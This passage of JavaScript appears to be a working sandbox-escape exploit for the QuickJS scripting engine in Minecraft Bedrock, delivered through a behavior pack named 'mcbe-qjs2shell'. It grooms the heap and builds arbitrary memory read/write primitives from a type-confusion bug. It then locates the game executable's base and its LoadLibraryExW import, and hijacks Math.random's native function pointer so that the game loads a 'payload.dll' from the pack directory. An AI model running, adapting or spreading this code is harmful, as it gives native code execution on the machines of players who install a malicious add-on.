                "RWB2 WRITE char0=0x" +
                  ch0.toString(16) +
                  " restored=0x" +
                  ch0b.toString(16),
              );
              done = true;
              break;
            }
          }
          if (!done) say("RWB2 MISS");
        } catch (e) {
          say("RWB2 EXC " + e);
        }
        break;
      }
      // ---- rwx: clean groom + parameterized fire + R/W window (goal 206) ----
      case "rwx1": {
        try {
          if (!G.drain2) G.drain2 = [];
          for (let i = 0; i < 96; i++)
            G.drain2.push(
              ("d2" + String(G.drain2.length).padStart(4, "0")).padEnd(20, "x"),
            );
          G.rwx = {};
          G.rwx.atk = [1.5, 2.5, 3.5];
          G.rwx.atk[1] = b2f(0x41414141, 0x42424242);
          G.rwx.atk[2] = b2f(0x00000001, 0x00000001);
          G.rwx.vic = new ArrayBuffer(0x400);
          const vv = new Uint8Array(G.rwx.vic);
          vv[0] = 0x56;
          vv[1] = 0x58;
          vv[2] = 0x32;
          G.rwx.s3 = "S".repeat(16);
          say("RWX1 OK drain2=" + G.drain2.length);
        } catch (e) {
          say("RWX1 EXC " + e);
        }
        break;
      }
      case "rwx2": {
        try {
          const Fh = BigInt("0x" + (parts[1] || "0"));
          const L = parseInt(parts[2] || "1", 16);
          const ph = parts[3] || "";
          const slot = parseInt(parts[4] || "2", 10);
          const bytes = [];
          for (let i = 0; i + 1 < ph.length; i += 2)
            bytes.push(parseInt(ph.substr(i, 2), 16));
          let payload = "";
          for (const b of bytes) payload += String.fromCharCode(b);
          G.rwx.atk[slot] = b2f(0x00000001, L >>> 0);
          const poison = b2f(
            Number(Fh & 0xffffffffn) >>> 0,
            Number((Fh >> 32n) & 0xffffffffn) >>> 0,
          );
          var r = fireAddLoc4(poison, payload);
          say(
            "RWX2 F=0x" +
              Fh.toString(16) +
              " L=0x" +
              L.toString(16) +
              " plen=" +
              bytes.length +
              " tof=" +
              typeof r,
          );
        } catch (e) {
          say("RWX2 EXC " + e);
        }
        break;
      }
      case "rwxr": {
        try {
          const off = parseInt(parts[1] || "0", 10);
          const len = Math.min(parseInt(parts[2] || "32", 10), 96);
          const v = new Uint8Array(G.rwx.vic, off, len);
          let s = "";
          for (let i = 0; i < len; i++) s += v[i].toString(16).padStart(2, "0");
          say("RWXR @" + off + " " + s);
        } catch (e) {
          say("RWXR EXC " + e);
        }
        break;
      }
      case "rwxw": {
        try {
          const off = parseInt(parts[1] || "0", 10);
          const ph = parts[2] || "";
          const v = new Uint8Array(G.rwx.vic, off, ph.length / 2);
          for (let i = 0; i + 1 < ph.length; i += 2)
            v[i / 2] = parseInt(ph.substr(i, 2), 16);
          say("RWXW @" + off + " " + ph.length / 2 + "B ok");
        } catch (e) {
          say("RWXW EXC " + e);
        }
        break;
      }
      case "rwxp": {
        try {
          const off = parseInt(parts[1] || "0", 10);
          const v = new Uint8Array(G.rwx.vic, off, 64);
          let s = "";
          for (let i = 0; i < 64; i++) s += v[i].toString(16).padStart(2, "0");
          say("RWXP DUMP " + s);
          let run = 0,
            rs = -1;
          for (let i = 0; i < 64; i++) {
            if (v[i] === 0x53) {
              if (run === 0) rs = i;
              run++;
              if (run >= 8) break;
            } else run = 0;
          }
          if (run >= 8) {
            say("RWXP SRUN at " + rs);
            const w = new Uint8Array(G.rwx.vic, off + rs, 1);
            w[0] = 0x4b;
            const ch = G.rwx.s3.charCodeAt(0);
            say(
              "RWXP WRITE ch0=0x" +
                ch.toString(16) +
                (ch === 0x4b ? " KHIT" : " KMISS"),
            );
            w[0] = 0x53;
            say("RWXP RESTORED ch0=0x" + G.rwx.s3.charCodeAt(0).toString(16));
          } else say("RWXP NOSRUN");
        } catch (e) {
          say("RWXP EXC " + e);
        }
        break;
      }
      // ---- header-string spray + vic spray (robust JSAB adjacency) ----
      case "rwx5": {
        try {
          {
            let tmpo = [];
            for (let i = 0; i < 256; i++) tmpo.push({ x: i, y: i });
            tmpo = null;
          }
          if (!G.drain2) G.drain2 = [];
          for (let i = 0; i < 192; i++)
            G.drain2.push(
              ("d5" + String(G.drain2.length).padStart(4, "0")).padEnd(20, "x"),
            );
          if (!G.hv) G.hv = [];
          for (let i = 0; i < 64; i++) {
            G.hv.push(String.fromCharCode(1, 0, 0, 0, 9, 0, 0, 0));
            const v = new ArrayBuffer(0x400);
            const w = new Uint8Array(v);
            w[0] = 0x56;
            w[1] = 0x58;
            w[2] = 0x33;
            G.hv.push(v);
          }
          if (!G.rwx) G.rwx = {};
          G.rwx.hv = G.hv;
          G.rwx.s3 = "S".repeat(16);
          say("RWX5 OK hv=" + G.hv.length + " drain2=" + G.drain2.length);
        } catch (e) {
          say("RWX5 EXC " + e);
        }
        break;
      }
      case "rwx6": {
        try {
          const idx = parseInt(parts[1] || "0", 10);
          G.rwx.vic = G.hv[idx];
          say("RWX6 vic=" + idx + " bl=" + G.rwx.vic.byteLength);
        } catch (e) {
          say("RWX6 EXC " + e);
        }
        break;
      }
      // ---- parameterized REAL oneLiner fire ----
      case "fire3": {
        try {
          const Fh = (parts[1] || "0").replace(/^0x/, "");
          const ph = parts[2] || "";
          const pb = new ArrayBuffer(8);
          new BigUint64Array(pb)[0] = BigInt("0x" + Fh);
          const poison = new Float64Array(pb)[0];
          const bytes = [];
          for (let i = 0; i + 1 < ph.length; i += 2)
            bytes.push(parseInt(ph.substr(i, 2), 16));
          let payload = "";
          for (const b of bytes) payload += String.fromCharCode(b);
          const r = fireAddLoc4(poison, payload);
          say(
            "FIRE3 F=0x" +
              Fh +
              " plen=" +
              bytes.length +
              " tof=" +
              typeof r +
              " len=" +
              (typeof r === "string" ? r.length : "na"),
          );
        } catch (e) {
          say("FIRE3 EXC " + e);
        }
        break;
      }
      // ---- finale marker arrays (values[0]=Math.random JSValue, 1.1/2.2 anchor, owned scratch after) ----
      case "finprep":
        {
          try {
            G.mrarrA = [
              Math.random,
              1.1,
              2.2,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
            ];
            G.mrarrB = [
              Math.random,
              1.1,
              2.2,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
            ];
            say("FINPREP A=" + G.mrarrA.length + " B=" + G.mrarrB.length);
          } catch (e) {
            say("FINPREP EXC " + e);
          }
          break;
        }
        function doFin(ctlIdx, roamIdx, fo, S, mode, argMarkerArg) {
          try {
            G.finOK = false;
            G.finRv = undefined;
            G.finErr = null;
            let PATHW = "payload.dll"; // last-resort stub: never fired (see PPMODE guard below)
            const PATHW_FB = PATHW;
            let PPMODE = "fallback";
            const ctl = new Uint8Array(G.hv[ctlIdx]);
            const ADO = fo + 0x20;
            say(
              "FIN ctl=" +
                ctlIdx +
                " roam=" +
                roamIdx +
                " o=" +
                fo +
                " S=0x" +
                S.toString(16) +
                " mode=" +
                mode,
            );
            const hdr = [
              ctl[fo],
              ctl[fo + 1],
              ctl[fo + 2],
              ctl[fo + 3],
              ctl[fo + 4],
            ];
            say("FIN F_y hdr@" + fo + " = " + hdr.join(","));
            if (!(
              hdr[0] === 1 &&
              hdr[1] === 0 &&
              hdr[2] === 0 &&
              hdr[3] === 0 &&
              (hdr[4] === 9 || hdr[4] === 15)
            ))
              throw new Error("F_y header sanity failed");
            function aim(addr) {
              for (let i = 0; i < 8; i++)
                ctl[ADO + i] = Number((addr >> BigInt(8 * i)) & 0xffn);
            }
            function rd64(a) {
              aim(a);
              return new DataView(G.hv[roamIdx]).getBigUint64(0, true);
            }
            function rd32(a) {
              aim(a);
              return new DataView(G.hv[roamIdx]).getUint32(0, true);
            }
            function rd16(a) {
              aim(a);
              return new DataView(G.hv[roamIdx]).getUint16(0, true);
            }
            function rdwin(a, n) {
              aim(a);
              return new Uint8Array(G.hv[roamIdx], 0, n);
            }
            function wr64(a, v) {
              aim(a);
              new DataView(G.hv[roamIdx]).setBigUint64(0, v, true);
            }
            function wrblk(a, bytes) {
              aim(a);
              new Uint8Array(G.hv[roamIdx], 0, bytes.length).set(bytes);
            }
            aim(S);
            const rs = new Uint8Array(G.hv[roamIdx], 0, 16);
            let rok = true;
            for (let i = 0; i < 16; i++)
              if (rs[i] !== ctl[i]) {
                rok = false;
                break;
              }
            say("FIN roamer sanity " + (rok ? "OK" : "FAIL"));
            if (!rok) throw new Error("roamer mismatch");
            // 1. marker scan -> Math.random JSCFunction JSObject + owned scratch
            const pat = [
              0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x9a, 0x99, 0x99,
              0x99, 0x99, 0x99, 0xf1, 0x3f, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00,
              0x00, 0x00, 0x9a, 0x99, 0x99, 0x99, 0x99, 0x99, 0x01, 0x40, 0x08,
              0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
            ];
            const PATLEN = 40;
            function matchAt(w, s) {
              for (let j = 0; j < PATLEN; j++) {
                if (w[s + j] !== pat[j]) return false;
              }
              return true;
            }
            function findMarker(lo, hi) {
              let tail = null;
              for (let a = lo; a < hi; a += 0x400n) {
                const w = rdwin(a, 0x400);
                let p = 0;
                for (;;) {
                  const i = w.indexOf(0xf1, p);
                  if (i < 14) break;
                  if (i + 26 <= 0x400 && matchAt(w, i - 14))
                    return a + BigInt(i - 14);
                  p = i + 1;
                  if (p >= 0x400) break;
                }
                if (tail) {
                  const tl = tail.length;
                  for (let s = Math.max(0, tl - (PATLEN - 1)); s < tl; s++) {
                    let ok2 = true;
                    for (let j = 0; j < PATLEN; j++) {
                      const b = s + j < tl ? tail[s + j] : w[s + j - tl];
                      if (b !== pat[j]) {
                        ok2 = false;
                        break;
                      }
                    }
                    if (ok2) return a - BigInt(tl - s);
                  }
                }
                tail = w.slice(0x3d8, 0x400);
              }
              return null;
            }
            let markerAddr = null;
            const argMarker =
              argMarkerArg !== undefined && argMarkerArg !== null
                ? BigInt(argMarkerArg)
                : 0n;
            if (argMarker !== 0n) {
              // calibrator-supplied marker address: verify the pattern in-situ
              const mv = rdwin(argMarker, PATLEN);
              if (!matchAt(mv, 0))
                throw new Error("passed markerAddr pattern mismatch");
              markerAddr = argMarker;
              say(
                "FIN markerAddr (passed) verified @0x" +
                  markerAddr.toString(16),
              );
            } else {
              // LEAK-ANCHORED marker — the pairs (and thus S) can sit
              // in a recycled freelist region far from the 0x2a0 marker allocation,
              // and blind range scans hit unmapped pages. Instead leak G.mrarrA's
              // JSObject pointer with the stale-read oracle (object tag ff*8), read
              // the object, take its
              // u.array.values pointer (a live-object field — always mapped), and
              // verify the MARK1 pattern in-situ. markerAddr = values+8.
              try {
                leakPhase2(G.mrarrA, 24);
                const cM = G.leakCnts[G.leakCnts.length - 1];
                const bM = [];
                for (let i = 0; i < 10; i++) {
                  const c = cM[i] || {};
                  let best = -1,
                    bc = -1,
                    bestnz = -1,
                    bnzc = -1;
                  for (const k in c) {
                    const x = parseInt(k, 10),
                      n = c[k];
                    if (n > bc) {
                      bc = n;
                      best = x;
                    }
                    if (x !== 0 && n > bnzc) {
                      bnzc = n;
                      bestnz = x;
                    }
                  }
                  if (i <= 4) bM.push(bnzc >= 8 ? bestnz : bc >= 0 ? best : 0);
                  else bM.push(bc >= 0 ? best : 0);
                }
                if (bM[7] === 255 && bM[8] === 255 && bM[9] === 255) {
                  let v = 0n;
                  for (let i = 6; i >= 0; i--) v = (v << 8n) | BigInt(bM[i]);
                  v = v << 8n;
                  say(
                    "FIN marker-leak obj=0x" +
                      v.toString(16) +
                      " b=" +
                      bM.join(","),
                  );
                  if (v > 0x10000n && v < 1n << 48n) {
                    const ow = rdwin(v, 0x140);
                    for (let off = 0x30; off + 16 <= 0x140; off += 8) {
                      let q = 0n;
                      for (let t = 7; t >= 0; t--)
                        q = (q << 8n) | BigInt(ow[off + t]);
                      if (q < 0x10000n || q >= 1n << 48n || (q & 0xfn) !== 0n)
                        continue;
                      let hit = false;
                      try {
                        const wq = rdwin(q, 0x40);
                        hit = matchAt(wq, 8);
                      } catch (e) {}
                      if (hit) {
                        markerAddr = q + 8n;
                        say(
                          "FIN marker(leak) @0x" +
                            markerAddr.toString(16) +
                            " objoff=0x" +
                            off.toString(16),
                        );
                        break;
                      }
                    }
                  }
                } else {
                  say("FIN marker-leak cert BAD b=" + bM.join(","));
                }
              } catch (e) {
                say("FIN marker-leak EXC " + e);
              }
              if (markerAddr === null) {
                // fallback: tight ranges only (unmapped-page SEGV risk)
                for (const r of [
                  [S, S + 0x40000n],
                  [S - 0x40000n, S],
                  [S + 0x40000n, S + 0x100000n],
                  [S - 0x100000n, S - 0x40000n],
                ]) {
                  markerAddr = findMarker(r[0], r[1]);
                  if (markerAddr !== null) break;
                }
              }
            }
            if (markerAddr === null)
              throw new Error("marker not found in scan");
            const mrObj = rd64(markerAddr - 8n);
            const scratch = markerAddr + 40n;
            const sz = rdwin(scratch, 16);
            let zok = true;
            for (let i = 0; i < 16; i++)
              if (sz[i] !== 0) {
                zok = false;
                break;
              }
            say(
              "FIN marker @0x" +
                markerAddr.toString(16) +
                " mrObj=0x" +
                mrObj.toString(16) +
                " scratch=0x" +
                scratch.toString(16) +
                " zero=" +
                zok,
            );
            if (!zok) throw new Error("scratch not zero");
            // 2. module base
            const cfn0 = rd64(mrObj + 0x40n);
            say("FIN c_function = 0x" + cfn0.toString(16));
            if (cfn0 === 0n) throw new Error("cfn null");
            let base = 0n;
            for (let a = cfn0 & ~0xffffn; a > 0n; a -= 0x10000n) {
              if (rd16(a) === 0x5a4d) {
                base = a;
                break;
              }
            }
            if (base === 0n) throw new Error("MZ scan failed");
            const lfanew = rd32(base + 0x3cn);
            if (rd32(base + BigInt(lfanew)) !== 0x4550)
              throw new Error("PE sig mismatch");
            say("FIN exe base = 0x" + base.toString(16));
            // ---- runtime pack-path self-location ----
            // chain: mrObj+0x38 -> JSContext* ; ctx+0x20 -> JSRuntime* ; scan
            // rt+-4MB + exe .data window for "behavior_packs/<packdir>" UTF-8
            // strings the engine itself used; absolute copy wins, else relative
            // + "games/com.mojang" root. ZERO hardcoded install-path constants.
            try {
              const PACKDIR = "mcbe-qjs2shell",
                DLLNAME = "payload.dll";
              const b2 = (s) => {
                const r = [];
                for (let i = 0; i < s.length; i++) r.push(s.charCodeAt(i));
                return r;
              };
              const N1 = b2("behavior_packs/" + PACKDIR),
                N2 = b2("behavior_packs\\" + PACKDIR),
                NR = b2("games/com.mojang");
              const findIn = (w, nd) => {
                const res = [];
                outer: for (let i = 0; i + nd.length <= w.length; i++) {
                  for (let j = 0; j < nd.length; j++)
                    if (w[i + j] !== nd[j]) continue outer;
                  res.push(i);
                }
                return res;
              };
              const strAround = (hit) => {
                // string containing hit: [hit-0x100, hit+0x300]
                const lo = (hit - 0x100n) & ~0xffn;
                const w = rdwin(lo, 0x400);
                const h = Number(hit - lo);
                let st = 0,
                  en = 0x400;
                for (let i = h - 1; i >= 0; i--)
                  if (w[i] === 0) {
                    st = i + 1;
                    break;
                  }
                for (let i = h; i < 0x400; i++)
                  if (w[i] === 0) {
                    en = i;
                    break;
                  }
                let s = "";
                for (let i = st; i < en; i++) s += String.fromCharCode(w[i]);
                return { s, start: lo + BigInt(st) };
              };
              const isAbs = (s) =>
                s.length > 3 &&
                s.charCodeAt(1) === 58 &&
                (s.charCodeAt(2) === 47 || s.charCodeAt(2) === 92);
              const ctxP = rd64(mrObj + 0x38n),
                rtP = ctxP !== 0n ? rd64(ctxP + 0x20n) : 0n;
              say(
                "PPATH ctx=0x" +
                  ctxP.toString(16) +
                  " rt=0x" +
                  rtP.toString(16),
              );
              // needle-anchored extraction — the pack-dir path ENDS exactly at the
              // needle, so NO NUL termination is required: scan back <=0x120 for an 'X:/' drive
              // anchor. Catches the engine's non-NUL copies (content-log 'Pack Stack' line, the
              // directory-enumeration cache) as well as NUL-terminated std::string copies.
              // Rejected: script-source/QuickJS self-hits (no anchor), the harness's own source tree marker (the script's own
              // rig fallback constant), non-pack layouts (no com.mojang / minecraftWorlds).
              // a separator after the pack name is a valid terminator -
              // the extracted prefix still ends at the pack directory, and the
              // strings that continue into scripts/ are exactly the engine's
              // records of files it opened out of the executing pack copy.
              const pathAfterOK = (c) =>
                !(
                  (c >= 0x41 && c <= 0x7a) ||
                  (c >= 0x30 && c <= 0x39) ||
                  c === 0x5f ||
                  c === 0x2e ||
                  c === 0x2d
                );
              const extractAt = (hit) => {
                const nd = N1.length;
                const dw = rdwin(hit - 0x120n, 0x120 + nd + 4);
                const end = 0x120 + nd;
                const cA = dw[end];
                if (cA !== 0 && !pathAfterOK(cA)) return null;
                let st = -1;
                for (let i = 0x120 - 3; i >= 0; i--) {
                  const c = dw[i];
                  if (
                    c >= 0x41 &&
                    c <= 0x7a &&
                    dw[i + 1] === 0x3a &&
                    dw[i + 2] === 0x2f
                  ) {
                    st = i;
                    break;
                  }
                }
                if (st < 0) return null;
                if (end - st < 40 || end - st > 0x200) return null;
                let s = "";
                for (let i = st; i < end; i++) {
                  const c = dw[i];
                  if (c < 0x20 || c > 0x7e) return null;
                  s += String.fromCharCode(c);
                }
                if (
                  s.indexOf("com.mojang") < 0 &&
                  s.indexOf("minecraftWorlds") < 0
                )
                  return null;
                if (s.indexOf("QJSRCE_SRC") >= 0) return null;
                return s;
              };
              const wins = [];
              if (rtP > 0x10000n) {
                wins.push([rtP, rtP + 0xc00000n]);
                wins.push([rtP - 0x400000n, rtP]);
              }
              wins.push([base + 0x12800000n, base + 0x12900000n]); 
              let absHit = null,
                relHit = null,
                rootHit = null;
              if (G.pp && G.pp.absHit) {
                absHit = G.pp.absHit;
                say("PPATH reused G.pp.absHit");
              } else {
                const MAXC = 8;
                const rank = (s) =>
                  s.indexOf("minecraftWorlds") >= 0
                    ? 0
                    : s.indexOf("development_behavior_packs") >= 0
                      ? 1
                      : s.indexOf("behavior_packs") >= 0
                        ? 2
                        : 3;
                const isSelf = (a, off) => {
                  try {
                    const nd = N1.length;
                    const t = rdwin(a + BigInt(off) + BigInt(nd), 10);
                    return (
                      (t[0] === 0x2f || t[0] === 0x5c) &&
                      t[1] === 0x73 &&
                      t[2] === 0x63 &&
                      t[3] === 0x72 &&
                      t[4] === 0x69 &&
                      t[5] === 0x70 &&
                      t[6] === 0x74
                    );
                  } catch (e) {
                    return false;
                  }
                };
                const cands = [];
                scanloop: for (const w of wins) {
                  for (let a = w[0]; a < w[1]; a += 0x380n) {
                    if (a < 0x10000n) break;
                    let v;
                    try {
                      v = rdwin(a, 0x400);
                    } catch (e) {
                      continue;
                    }
                    for (const off of findIn(v, N1)) {
                      const s = extractAt(a + BigInt(off));
                      if (s !== null) {
                        const self = isSelf(a, off);
                        let ci = -1;
                        for (let k = 0; k < cands.length; k++)
                          if (cands[k].s === s) ci = k;
                        if (ci < 0 && cands.length < MAXC) {
                          cands.push({ s: s, self: self });
                          ci = cands.length - 1;
                        } else if (ci >= 0 && self) cands[ci].self = true;
                        if (self) break scanloop;
                        if (rank(s) === 0 && ci >= 0) break scanloop;
                      }
                    }
                  }
                }
                if (cands.length > 0) {
                  let best = -1;
                  for (let ci = 0; ci < cands.length; ci++)
                    if (
                      cands[ci].self &&
                      (best < 0 || rank(cands[ci].s) < rank(cands[best].s))
                    )
                      best = ci;
                  if (best < 0) {
                    best = 0;
                    for (let ci = 1; ci < cands.length; ci++)
                      if (rank(cands[ci].s) < rank(cands[best].s)) best = ci;
                  }
                  absHit = cands[best].s;
                  if (cands.length > 1)
                    say(
                      "PPATH dual-copy cands=" +
                        cands.length +
                        (cands[best].self ? " pin=self" : " pin=rank") +
                        " pick=" +
                        absHit,
                    );
                }
              }
              say(
                "PPATH scan abs=" +
                  (absHit ? absHit : "null") +
                  " rel=" +
                  (relHit ? relHit : "null") +
                  " root=" +
                  (rootHit ? rootHit : "null"),
              );
              if (absHit) {
                PATHW = absHit + "/" + DLLNAME;
                PPMODE = "abs";
              }
              if (PPMODE === "fallback")
                say("PPATH FAILED - no resolved pack path");
            } catch (e) {
              say("PPATH EXC " + e + " - no resolved pack path");
            }
            G.ppMode = PPMODE;

            // 3. findImport(LoadLibraryExW)
            const peh = base + BigInt(lfanew);
            const nsec = rd16(peh + 6n),
              optsz = rd16(peh + 20n);
            const impRva = rd32(peh + 24n + 112n + 8n);
            let llxSlot = 0n;
            {
              const d0 = base + BigInt(impRva);
              for (let di = 0; di < 4096; di++) {
                const d = d0 + BigInt(di * 20);
                const oft = rd64(d),
                  nameRva = rd32(d + 12n),
                  ft = rd32(d + 16n);
                if (oft === 0n && nameRva === 0 && ft === 0) break;
                const tRva = oft !== 0n ? oft : BigInt(ft);
                let t = base + tRva,
                  idx = 0,
                  found = false;
                for (let k = 0; k < 8192; k++, t += 8n, idx++) {
                  const e = rd64(t);
                  if (e === 0n) break;
                  if ((e & 0x8000000000000000n) !== 0n) continue;
                  const nw = rdwin(base + (e & 0x7fffffffn) + 2n, 24);
                  let nm = "";
                  for (let i = 0; i < nw.length && nw[i] !== 0; i++)
                    nm += String.fromCharCode(nw[i]);
                  if (nm === "LoadLibraryExW") {
                    llxSlot = base + BigInt(ft) + BigInt(8 * idx);
                    found = true;
                    break;
                  }
                }
                if (found) break;
              }
            }
            if (llxSlot === 0n)
              throw new Error("LoadLibraryExW import not found");
            say("FIN LoadLibraryExW IAT slot = 0x" + llxSlot.toString(16));
            // 4. launcher seq: static RVA + signature verify
            const seqVA0 = base + 0xe939967n,
              entryVA0 = base + 0xe939900n;
            const sig = [0x41, 0xb8, 0x00, 0x08, 0x00, 0x00, 0x48, 0x8b, 0x0d];
            const sg = rdwin(seqVA0, 9);
            for (let i = 0; i < 9; i++)
              if (sg[i] !== sig[i])
                throw new Error("seq sig mismatch @" + i + " got " + sg[i]);
            const mis = mode === "mis";
            const entryVA = mis ? seqVA0 : entryVA0;
            if (!mis) {
              const pro = [0x48, 0x83, 0xec, 0x28, 0x48, 0x83, 0x3d];
              const pg = rdwin(entryVA0, 7);
              for (let i = 0; i < 7; i++)
                if (pg[i] !== pro[i])
                  throw new Error("prologue mismatch @" + i + " got " + pg[i]);
            }
            const disp9 = Number(BigInt.asIntN(32, rd64(seqVA0 + 9n)));
            const globVA = seqVA0 + 13n + BigInt(disp9);
            const disp17 = Number(BigInt.asIntN(32, rd64(seqVA0 + 17n)));
            const slotVA = seqVA0 + 21n + BigInt(disp17);
            if (slotVA !== llxSlot)
              throw new Error(
                "slot decode 0x" +
                  slotVA.toString(16) +
                  " != import 0x" +
                  llxSlot.toString(16),
              );
            let gHandle = 0n,
              gMode = 0n;
            if (!mis) {
              const dH = Number(BigInt.asIntN(32, rd64(entryVA0 + 7n)));
              gHandle = entryVA0 + 12n + BigInt(dH);
              const dM = Number(BigInt.asIntN(32, rd64(entryVA0 + 0x15n)));
              gMode = entryVA0 + 0x19n + BigInt(dM);
              if (gMode - gHandle !== 8n)
                throw new Error("state-global decode mismatch");
            }
            say(
              "FIN seq=0x" +
                seqVA0.toString(16) +
                " entry=0x" +
                entryVA.toString(16) +
                " (" +
                (mis ? "MISALIGNED" : "ALIGNED") +
                ") glob=0x" +
                globVA.toString(16) +
                " slot=0x" +
                slotVA.toString(16) +
                " gH=0x" +
                gHandle.toString(16) +
                " gM=0x" +
                gMode.toString(16),
            );
            // 5. plant UTF-16 path in scratch (owned marker-array storage)
            const pb = [];
            for (let i = 0; i < PATHW.length; i++) {
              const c = PATHW.charCodeAt(i);
              pb.push(c & 0xff, c >> 8);
            }
            pb.push(0, 0);
            wrblk(scratch, pb);
            const chk = rdwin(scratch, pb.length);
            let ceq = true;
            for (let i = 0; i < pb.length; i++)
              if (chk[i] !== pb[i]) {
                ceq = false;
                break;
              }
            if (!ceq) throw new Error("path writeback mismatch");
            say(
              "FIN path planted+verified (" +
                pb.length +
                "B) at 0x" +
                scratch.toString(16) +
                " mode=" +
                PPMODE,
            );
            // 6. prewrites + hijack + fire + restore
            const oG = rd64(globVA),
              oH = gHandle !== 0n ? rd64(gHandle) : 0n,
              oM = gMode !== 0n ? rd64(gMode) : 0n;
            say(
              "FIN originals glob=0x" +
                oG.toString(16) +
                " gH=0x" +
                oH.toString(16) +
                " gM=0x" +
                oM.toString(16),
            );
            if (mode === "dry") {
              say("FIN DRY RUN COMPLETE - all decodes verified, no fire");
              stage("fin dry ok (no fire)");
              G.finOK = true;
            } else if (PPMODE !== "abs") {
              // qjsrce: never fire on an unresolved pack path - the launcher tail
              // fault with no DLL loaded (no VEH) would crash the game.
              say(
                "FIN SKIP FIRE - pack path not resolved (mode=" + PPMODE + ")",
              );
              stage("fin no-fire: path mode=" + PPMODE);
              G.finErr = "pathmode:" + PPMODE;
            } else {
              wr64(globVA, scratch);
              if (gHandle !== 0n) {
                wr64(gHandle, 0n);
                wr64(gMode, 1n);
              }
              wr64(mrObj + 0x40n, entryVA);
              const rv = Math.random();
              wr64(mrObj + 0x40n, cfn0);
              wr64(globVA, oG);
              if (gHandle !== 0n) {
                wr64(gHandle, oH);
                wr64(gMode, oM);
              }
              G.finRv = rv;
              G.finOK = rv === 0;
              say(
                "FIN *** FINALE FIRED rv=" +
                  rv +
                  " typeof=" +
                  typeof rv +
                  (rv === 0 ? " CLEAN-0 *** SUCCESS ***" : " (NON-ZERO)") +
                  " - all slots restored",
              );
              // the window/fire confirmation is emitted ONLY here, AFTER the
              // fire returned clean (post-clean-return) - never before the box.
              stage(
                "fired rv=" +
                  rv +
                  (rv === 0 ? " ok (box+EVIL.txt, game alive)" : " (non-zero)"),
              );
            }
          } catch (e) {
            say("FIN EXC " + e);
            G.finErr = String(e);
            stage("fin fail: " + e);
          }
          // after EVERY finale attempt (success or failure) put every mutated
          // structure back, so leaving the world (Save & Quit) frees only valid
          // pointers - no leave crash, no stuck leaving screen.
          try {
            auRestore();
          } catch (e) {
            stage("RESTORE OUTER EXC " + e);
          }
        }
      case "fin": {
        try {
          const ctlIdx = parseInt(parts[1] || "-1", 10);
          const roamIdx = parseInt(parts[2] || "-1", 10);
          const fo = parseInt(parts[3] || "-1", 10);
          const S = BigInt(parts[4] || "0");
          const mode = parts[6] || "";
          doFin(ctlIdx, roamIdx, fo, S, mode, parts[5]);
        } catch (e) {
          say("FIN EXC " + e);
        }
        break;
      }

      case "sbg2": {
        try {
          if (G.hv && G.hv.length) {
            say("SBG2 EXC groom already built (one groom per session)");
            break;
          }
          {
            let tmpo = [];
            for (let i = 0; i < 256; i++) tmpo.push({ x: i, y: i });
            tmpo = null;
          }
          G.d30 = [];
          for (let i = 0; i < 2048; i++)
            G.d30.push(String.fromCharCode(2, 0, 0, 0, i & 0xff, 0, 0, 0));
          G.d30b = [];
          for (let i = 0; i < 2048; i++) G.d30b.push([1.5, 2.5, 3.5]);
          if (!G.drain2) G.drain2 = [];
          const pre = G.drain2.length;
          for (let i = 0; i < 1024; i++)
            G.drain2.push(
              ("d9" + String(pre + i).padStart(4, "0")).padEnd(20, "x"),
            );
          G.hv = [];
          for (let i = 0; i < 128; i++) G.hv.push(null);
          for (let i = 0; i < 64; i++) {
            G.hv[2 * i] = String.fromCharCode(1, 0, 0, 0, 9, 0, 0, 0);
            const v = new ArrayBuffer(0x400);
            const w = new Uint8Array(v);
            w[0] = 0x56;
            w[1] = 0x58;
            w[2] = 0x33;
            w[3] = 0x30 + i;
            G.hv[2 * i + 1] = v;
          }
          const d2a = [];
          for (let j = 0; j < 384; j++)
            d2a.push([
              Math.random,
              1.1,
              2.2,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
              0,
            ]);
          G.d2a = d2a;
          G.mrarrA = [
            Math.random,
            1.1,
            2.2,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
          ];
          G.mrarrB = [
            Math.random,
            1.1,
            2.2,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
          ];
          G.rwx = { hv: G.hv, s3: "S".repeat(16) };
          say(
            "SBG2 OK hv=128 d30=" +
              G.d30.length +
              " drain2=" +
              G.drain2.length +
              " MARKER-GROOM d2a=384",
          );
          stage("groom ok d30=" + G.d30.length + " drain2=" + G.drain2.length);
        } catch (e) {
          say("SBG2 EXC " + e);
          stage("groom fail: " + e);
        }
        break;
      }
      case "sblk2": {
        try {
          let LI0 = 0,
            LI1 = 2,
            R = 30;
          if (parts.length >= 3) {
            LI0 = parseInt(parts[1], 10);
            LI1 = parseInt(parts[2], 10);
            if (parts[3]) R = parseInt(parts[3], 10);
          } else if (parts[1]) {
            R = parseInt(parts[1], 10);
          }
          if (!G.hv || G.hv.length < 4) {
            say("SBLK2 EXC run groom first");
            break;
          }
          const m0 = leakPhase2(G.hv[LI0], R);
          const m1 = leakPhase2(G.hv[LI1], R);
          const cnt2 = G.leakCnts.slice(-2);
          function pFromCnt(cnt) {
            const b = [];
            for (let i = 0; i < 10; i++) {
              const c = cnt[i] || {};
              let best = -1,
                bc = -1,
                bestnz = -1,
                bnzc = -1;
              for (const k in c) {
                const x = parseInt(k, 10),
                  n = c[k];
                if (n > bc) {
                  bc = n;
                  best = x;
